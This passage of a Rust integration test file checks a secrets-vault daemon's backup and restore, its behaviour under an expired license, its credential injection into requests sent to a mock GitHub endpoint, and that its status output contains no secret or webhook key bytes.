                "export_passphrase": "wrong-passphrase",
                "overwrite": false,
                "backup": backup_json
            }),
        )
        .await
        .is_err());
    let restore = run_cli(&["vault", "restore", "--in", backup_path.to_str().unwrap()]);
    assert!(
        restore.status.success(),
        "{}",
        String::from_utf8_lossy(&restore.stderr)
    );
    let listed = client_b.call("List", json!({})).await.expect("list b");
    assert_eq!(listed["secrets"][0]["name"], "gh");
    let mut routes = HashMap::new();
    routes.insert(
        "*".into(),
        MockRoute {
            status: 200,
            body: "restored-ok".into(),
            require_substr: Some(REAL.to_string()),
        },
    );
    let origin = spawn_mock(routes).await.expect("mock");
    client_b
        .call(
            "SetOrigin",
            json!({ "host": "api.github.com", "addr": origin.addr.to_string() }),
        )
        .await
        .expect("origin");
    let outcome = run_via_daemon(
        &client_b,
        "github",
        &["api.github.com".into()],
        &[
            "python3".into(),
            "-c".into(),
            py_https("api.github.com", "GET", "/repos/o/r", ""),
        ],
        &cwd_b,
        30,
    )
    .await
    .expect("run b");
    assert_eq!(
        outcome.code, 0,
        "stdout={} stderr={}",
        outcome.stdout, outcome.stderr
    );
    assert!(outcome.stdout.contains("restored-ok"), "{}", outcome.stdout);
    assert!(!outcome.stdout.contains(REAL));
    guard_b.kill();
}

#[tokio::test]
async fn expired_license_warns_without_locking_vault() {
    let _lock = TEST_LOCK.lock().await;
    let mut fx = fixture().await;
    let expired = sign_test_license("Team", 1);
    std::fs::write(
        license_path(&fx.home),
        serde_json::to_vec_pretty(&expired).unwrap(),
    )
    .unwrap();
    let status = run_cli(&["status"]);
    let status_err = String::from_utf8_lossy(&status.stderr);
    let status_out = String::from_utf8_lossy(&status.stdout);
    assert!(status.status.success(), "{status_err}");
    assert!(
        status_err.contains("expired") || status_out.contains("expired"),
        "stdout={status_out} stderr={status_err}"
    );
    let json_status = fx
        .client
        .call("StatusJson", json!({}))
        .await
        .expect("status json");
    assert_eq!(json_status["license"]["expired"], true);
    assert_eq!(json_status["license"]["tier"], "Team");

    let export = run_cli(&[
        "audit",
        "export",
        "--out",
        fx._tmp.path().join("nope-export").to_str().unwrap(),
    ]);
    assert!(!export.status.success());
    let export_err = format!(
        "{}{}",
        String::from_utf8_lossy(&export.stdout),
        String::from_utf8_lossy(&export.stderr)
    );
    assert!(export_err.contains("expired"), "{export_err}");
    let expired_backup = fx._tmp.path().join("expired-ok.bak");
    let vault_export = run_cli(&["vault", "export", "--out", expired_backup.to_str().unwrap()]);
    assert!(
        vault_export.status.success(),
        "expired license must still allow vault export: {}",
        String::from_utf8_lossy(&vault_export.stderr)
    );
    let vault_restore = run_cli(&[
        "vault",
        "restore",
        "--in",
        expired_backup.to_str().unwrap(),
        "--overwrite",
    ]);
    assert!(
        vault_restore.status.success(),
        "expired license must still allow vault restore: {}",
        String::from_utf8_lossy(&vault_restore.stderr)
    );

    ensure_unlocked(&fx.client, "test-pass")
        .await
        .expect("unlock still works");
    let mut routes = HashMap::new();
    routes.insert(
        "*".into(),
        MockRoute {
            status: 200,
            body: "still-ok".into(),
            require_substr: Some(REAL.to_string()),
        },
    );
    let origin = spawn_mock(routes).await.expect("mock");
    fx.client
        .call(
            "SetOrigin",
            json!({ "host": "api.github.com", "addr": origin.addr.to_string() }),
        )
        .await
        .expect("origin");
    let outcome = run_via_daemon(
        &fx.client,
        "github",
        &["api.github.com".into()],
        &[
            "python3".into(),
            "-c".into(),
            py_https("api.github.com", "GET", "/repos/o/r", ""),
        ],
        &fx.cwd,
        30,
    )
    .await
    .expect("run");
    assert_eq!(outcome.code, 0, "{}", outcome.stderr);
    let drill = fx
        .client
        .call("DrillStart", json!({}))
        .await
        .expect("drill");
    assert!(drill.get("phantom").is_some());
    let home = fx.home.clone();
    let runtime = std::env::var("BSV_RUNTIME_DIR").unwrap_or_default();
    let etc = fx.etc.clone();
    let cli_drill = run_cli(&["drill"]);
    assert!(
        cli_drill.status.success(),
        "{}",
        String::from_utf8_lossy(&cli_drill.stderr)
    );
    std::env::set_var("BSV_HOME", &home);
    std::env::set_var("BSV_RUNTIME_DIR", &runtime);
    std::env::set_var("BSV_ETC_DIR", &etc);
    fx.guard.kill();
}

#[tokio::test]
async fn status_json_has_no_secret_or_sink_token_bytes() {
    let _lock = TEST_LOCK.lock().await;
    let tmp = tempfile::tempdir().expect("tmp");
    let siem_path = tmp.path().join("siem.toml");
    std::fs::write(
        &siem_path,
        format!(
            "webhook_url = \"http://127.0.0.1:9/alert\"\nwebhook_hmac_secret = \"{HMAC_SECRET}\"\n"
        ),
    )
    .unwrap();
    let mut fx = fixture_with_siem(Some(&siem_path)).await;
    fx.client
        .call("LicenseSet", sign_test_license("Team", 4_000_000_000))
        .await
        .expect("license");
    let output = run_cli(&["status", "--json"]);
    assert!(
        output.status.success(),
        "{}",
        String::from_utf8_lossy(&output.stderr)
    );
    let text = String::from_utf8_lossy(&output.stdout);
    let parsed: serde_json::Value = serde_json::from_str(&text).expect("json");
    assert_eq!(parsed["daemon"], "buttersauce-vaultd");
    assert!(parsed.get("bubblewrap").is_some());
    assert!(parsed.get("audit").is_some());
    assert!(parsed.get("siem").is_some());
    assert!(!text.contains(&fx.etc.display().to_string()));
    assert!(parsed.pointer("/org_policy/source").is_none());
    assert!(!text.contains(REAL));
    assert!(!text.contains(&fx.phantom));
    assert!(!text.contains(HMAC_SECRET));
    assert!(!text.contains("webhook_hmac_secret"));
    println!("bsv status --json:\n{text}");
    fx.guard.kill();
}
